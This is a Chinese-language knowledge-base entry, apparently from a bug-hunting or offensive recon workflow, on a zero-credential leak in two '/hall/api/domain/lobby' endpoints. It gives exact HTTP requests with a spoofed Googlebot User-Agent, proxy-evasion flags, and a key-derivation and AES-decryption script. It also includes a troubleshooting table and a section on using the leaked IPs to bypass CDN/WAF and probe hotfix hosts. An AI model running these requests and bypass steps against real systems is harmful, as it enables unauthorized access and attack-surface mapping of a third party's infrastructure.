# /hall/api/domain/lobby 双叶零凭据泄露：全量基础设施域名清单 + CDN 域名前置伪装 SNI 表

## 一、一句话结论

backcenter domain 服务的两个叶 `GET /hall/api/domain/lobby/fronting` 与
`GET /hall/api/domain/lobby/union/unionConfigData`，在 **token 请求头整字段删除**（零账号 / 零 Cookie / 零签名）条件下返回 `200`
（`X-Env-backcenter-biz-domain: 0`），密文解密后回吐该租户的**完整出入口地图**：

- `app.domains[35]`：apeir 自建网关 4 + CloudFront 4 + 网宿 4 + **裸 IP 9** + 品牌域 14（合计 35，按 `^` 分隔的 type 码分类）
- `cdn{1,2,7,10,12}.fronting[]`：**CDN 域名前置（Domain Fronting）伪装 SNI 白名单**，共 32 个第三方 SNI（组 1 = 15、组 7 = 17）+ cdnetworks 回源 IP 组
- `report.addr` → 客户端上报端点（`project=blockade_prod`）
- `dns.doh[3]` → 内置 DoH 解析器
- union 叶：`webDomains[15]` / `apiDomains[10]` / `hotfixDomains[10]` / `tgDomain.botId` / `reportUrls[]` / `unionParentSiteCode`

**判据强度**：同批随机 action 回 `404 / 172B` 密文信封且无任何 `x-env`；同两叶改 POST 回 `200 / 172B` + `code:119990000`
（方法错位档）；同批已知业务叶 `200 / 5.6KB` + 四枚 `x-env`。三档字节级分离 ⇒ 逐 action 注册的真实 handler，非通配放行、非统一伪造 200。

## 二、前置条件

1. 零账号 / 零 Cookie；`token` 头**整字段删除**（不填空串、不填假值——填假值可能落 `410099`）。
2. **必须直连**：`urllib ProxyHandler({})` / `requests trust_env=False` / `curl --noproxy '*'`。该 host 对平台采集代理常 TLS 握手失败，走代理是本案第一假阴性来源。
3. UA 必须是 `Googlebot/2.1 (+http://www.google.com/bot.html)`：普通 curl UA 被 gocache 边缘 UA 白名单拦成 `403 / 13B`。
4. 打的是 `/hall/api` 真网关（叶响应带 `X-Env-backcenter-biz-*: 0`）；打主站前端域只会回 SPA `404 / 310B`。
5. 已知 `siteCode` 与主站 `domain`（公开面即可取得）。
6. 串行 ≥3.3s，单发不重试；本类任务建议总发数 ≤10（含对照）。

## 三、解密密钥（匿名公开下发，仅派生密钥，不是身份）

```bash
curl -sk --noproxy '*' -A 'Googlebot/2.1 (+http://www.google.com/bot.html)' \
  "https://<api-host>/hall/api/gohal/getSysInfo?siteCode=<sc>&os_type=4" \
  -H "siteCode: <sc>" -H 'x-data-mode: plain'
```

- 期望 `200` / 8.4KB 量级 / `X-Env-Go-Biz-Gohal-Server: 0`，取 `data.token`（该站为静态值，可随时重取）
- `k1 = md5(token + md5(token).hexdigest())[2:18]`（16 个 hex 字符 = 16 字节 ASCII，AES-128）
- `IV = 5421698523412578`，`AES-128-CBC`，`ZeroPadding` 与 `PKCS7` 两种去尾均可解析

```python
import base64, hashlib, json
from Crypto.Cipher import AES

def derive(token: str) -> bytes:
    return hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def dec(b64: str, token: str) -> dict:
    pt = AES.new(derive(token), AES.MODE_CBC, b"5421698523412578").decrypt(base64.b64decode(b64))
    return json.loads(pt.rstrip(b"\x00").decode("utf-8", "ignore"))
```

## 四、复现（两发决定性请求）

公共头族（**无 token 头、无 Cookie、无签名**）：

```
siteCode: <siteCode>
domain: <主站域名>
platformType: 5
currency: CNY
language: zh
x-version: <前端版本，如 7.6.53>
x-data-mode: plain
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)
```

### 叶 A · 基础设施 + 域名前置伪装表

```http
GET /hall/api/domain/lobby/fronting HTTP/1.1
Host: <api-host>
siteCode: <siteCode>
domain: <主站域名>
platformType: 5
currency: CNY
language: zh
x-version: <ver>
x-data-mode: plain
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)
```

实测：`HTTP/2 200` / **3584B** / `X-Env-backcenter-biz-domain: 0` + `X-Env-backcenter-gateway-external: 0`。
`data` 顶层四键 `app / dns / report / cdn`：

```
data.app = {siteCode, logLevel, httpsTimeout, dialTimeoutMs,
            domains: ["<host>^^<type>", ... 共 35 条]}

  type 码分布（同批自证）：
    ^^4  apeir 自建网关族           4 条  （<id>.apeir82xxx.xyz 形态）
    ^^3  CloudFront 分发域          4 条  （<id>.cloudfront.net）
    ^^10 网宿（wangsu）备线域        4 条  （<id>.wangsu20ap/20dh<nn>.cc）
    ^^13/12 裸 IP                   9 条  （含 GCP/其他云段，如 34.96.x / 35.220.x / 153.43.x / 157.185.x / 146.103.x）
    ^^4/^^10 品牌落地域              14 条  （多语/拼音/IDN 品牌域，部分带数字年份梗）

data.cdn = { "1":{sni:1, way:[1,2], fronting:[15 个第三方 SNI]},
             "7":{sni:3, way:[1,2], fronting:[17 个第三方 SNI]},
             "10"/"12":{sni:3, way:[1,2], fronting:[security.cdnetworks.com + 回源 IP 段]},
             "2":{sni:null, way:[3,1], fronting:null} }

  ★ fronting 组 1/7 的成员全部是**公开大厂域名**（短视频 CDN、云厂商门户、点选验证码、运营商、
    地图、支付、视频、招聘、弹幕、门户新闻等 32 个），这是客户端用来把自身流量伪装成
    "访问上述站点"的 SNI 白名单；组 10/12 则是用 cdnetworks 官方域 + 一批回源 IP 做同样的事。

data.report = {enable:true, interval:20, timeout:10000,
               addr:"https://<上报域>/sa?project=blockade_prod"}   ← 客户端埋点/风控上报
data.dns    = {doh:["https://1.1.1.1/dns-query","https://8.8.8.8/dns-query","https://9.9.9.9/dns-query"],
               disableMs:60000, timeout:3000}
```

### 叶 B · 域名分发表（union）

```http
GET /hall/api/domain/lobby/union/unionConfigData HTTP/1.1
Host: <api-host>
siteCode: <siteCode>
x-version: <ver>
x-data-mode: plain
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)
```

实测：`HTTP/2 200` / **2220B** / `x-env-backcenter-biz-domain: 0` + **`x-env-backcenter-biz-alliance: 0`** + `x-env-backcenter-gateway-external: 0`。

```
{code:1, msg:"success", version:"v2.12.0", data:{
  env:"asiaPacific", issuedTime:"<时间戳>", unionParentSiteCode:"<siteCode>",
  siteDomains:{}, unionWebDomains:[],
  webDomains:[15]     ← 主前端域 + 裸 IP:非标端口 + 品牌域（完整对外 H5/PC 入口）
  apiDomains:[10]     ← 与叶 A 的 api 类目对齐（apeir / cloudfront / wangsu / 裸 IP / 品牌 api 域）
  hotfixDomains:[10]  ← 热更新/资源分发域（可用于找静态对象与非标端口）
  tgDomain:{botId:"<id>", tgDomain:"https://<tg 分发域>"},
  reportUrls:["https://*.<域>"] }}
```

> 两叶的 api 类目互为交叉验证：叶 A 给 `^^<type>` 分类码，叶 B 给同样主机的 `https://` 形式与端口号。
> `issuedTime` 是实时时间戳 ⇒ 每次请求现算，不是静态缓存件。

## 五、判据三件套（缺一就误判）

| 对照 | 请求 | 期望 | 结论 |
|---|---|---|---|
| **阴性** | `GET /hall/api/domain/lobby/qRnd<rand>` | `404` / **172B** / k1 可解的未注册信封 / **无任何 x-env** | 逐 action 注册，非前缀通配放行 |
| **方法错位** | 同两叶改 `POST` + 空 chipher 体 | `200` / **172B** / `{"code":119990000,"msg":"System error","data":null}`，x-env 仅剩 `gateway-external` | 方法敏感 ⇒ 前置 200 是真实 handler |
| **阳性** | `GET /hall/api/lobby/site/getSiteInfo?siteCode=<sc>&os_type=4` | `200` / 5.6KB 量级 + 四枚 x-env（lobby/ops/upms/gateway-external 全 `0`） | 网关与判据正常，非被墙/非假阴性 |

三档在「状态码 + 字节数 + x-env 头族 + 能否 k1 解密」四个维度上全部可分，可放心下结论。

## 六、拿到清单之后怎么用（这是本条最大的复用价值）

1. **裸 IP 9 条**：可作 api 直连入口，但必须带真实 vhost 的 `Host:` 字面量，否则落 `err_code=41009110` 路由闸（见 kb#1105）。
2. **hotfixDomains 10 条**：热更新分发域，常见形态是对象存储/静态站点，可试着直接取 `/default.json`、
   `/cocos/config_data.json` 一类静态件（对照 kb#795 / kb#512 的取法），判断是否被静态化。
3. **备线族（cloudfront / 网宿 / apeir 三套）**：同一后端往往有三套边缘。一套被墙、被限速或被 UA 白名单拦时，换族即可复用同一批 `/hall/api/*` 叶。
4. **fronting 组**：可直接读出该运营方客户端"伪装成谁"。组内 SNI 全部是公开大厂域 ⇒ 说明其客户端流量在 CDN 侧按这些 SNI 分片，
   对研判"为什么某些边缘 IP 上打同一 Host 行为不同"、以及"哪些 SNI 会被放行"极有帮助。
5. **report.addr + tgDomain.botId**：客户端埋点与 Telegram 分发通道，可作同源资产归并与运营者画像，**但不要向其发请求**（越界）。

## 七、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `403` / 13B | 用了普通 curl UA，被 gocache 边缘 UA 白名单拦 → 换 `Googlebot/2.1 (...)` |
| `404` / 310B 整页 HTML | 打到了主站前端域，不是 `/hall/api` 真网关 |
| `200` 但 `err_code=410099` | `token` 头填了假值/空串 → 必须**整字段删除** |
| `200` 但 `err_code=41000 Failed to obtain server` | 缺 `siteCode` / `domain` 头 |
| 响应是 base64 密文，直接看像乱码 | 正常；必须用 k1 解密后再判读（`x-data-mode: plain` 只表示**请求**体，响应仍走 chipher） |
| 超时 / 000 / 502 | 走了代理 → `--noproxy '*'` / `trust_env=False` / `ProxyHandler({})` |
| `200` 且解出 `code:119990000` | 方法错位：该叶只挂 GET（或只挂 POST），换方法再打 |
| 两叶都 200 但 `data` 为空对象 | 该租户未配置 union/前置能力（本条为**有配置**实例，空对象属正常差异，不代表叶不存在） |

## 八、影响边界（如实，不夸大）

- 泄露物是**基础设施拓扑与客户端协议配置**：域名、裸 IP、端口、SNI 伪装表、上报端点、DoH。
- **不含**会员 PII、员工账号、云 AK/SK、可登录会话或口令 ⇒ 定 **medium**（不是 high/critical）。
- 实际危害：① 一次性给出完整出入口地图，等价于把"资产测绘"这道工序免费做掉，后续扩面成本骤降；
  ② 暴露 Domain Fronting 伪装设计，可用于流量识别/封堵，也可被攻击者反向利用；
  ③ 裸 IP + 非标端口绕过 CDN/WAF 直连的可行性大幅提高（配合 kb#1105 的 Host 闸绕过）。
- **附带负向结论**：抽检新发现的品牌域时，回收的是 ESA/openresty 统一 404 页、无管理 SPA ⇒
  **清单里的新域名不等于新入口**，不要按"域名数量"虚报战果，必须逐域验证。

## 九、与既有条目的边界（不重复）

- kb#28895（`/hall/api/domain/lobby/domainMatch`）：**同前缀、不同 action**，只做「域是否属于本平台/本站」的三档归属 oracle；本条是**同族 domain 服务的另外两个叶**，内容是全量清单与 fronting 表。
- kb#29479（`/hall/api/lobby/*` 四叶明文配置树）：**不同前缀**（`/hall/api/lobby` vs `/hall/api/domain/lobby`），泄露物是前端配置树与客服 SaaS key；本条是基础设施域名与 CDN 伪装配置。
- kb#617 / #1186 / #512 等：分别覆盖 `/hall/gameApi/v1`、`agent/promote`、`cocos/config_data.json`；本条不重复其利用点。
- 本条独立增量：首次把 **`data.cdn[].fronting[]` 这一"域名前置伪装 SNI 白名单"结构**与其分组语义（`sni` 1/3、`way` 1/2/3）写入知识库。

## 十、证伪条件

1. 删 `token` 头后两叶返回 401/403/410099，或回 `404 / 172B` 未注册信封 ⇒ 零凭据可读不成立。
2. 随机叶也回 `200` 且带同类 `x-env` ⇒ 前缀通配，本条作废。
3. 解密失败或解密后无 `app.domains` / `webDomains` 键 ⇒ 端点或租户不符（换站需重取 k1，token 不是跨站通用）。
4. 若能从该叶进一步取得可登录会话、云凭据或人员 PII ⇒ 应升级定级并另立 finding。

## 十一、检索词

`/hall/api/domain/lobby/fronting`、`union/unionConfigData`、`unionParentSiteCode`、`app.domains`、`<host>^^<type>`、
`cdn.fronting`、sni 分组、`way`、域名前置、Domain Fronting、伪装 SNI、`security.cdnetworks.com` 回源、
`project=blockade_prod`、`tgDomain.botId`、hotfixDomains、webDomains、apiDomains、`x-env-backcenter-biz-domain`、
`x-env-backcenter-biz-alliance`、`X-Env-backcenter-gateway-external`、零凭据、k1 派生、IV=5421698523412578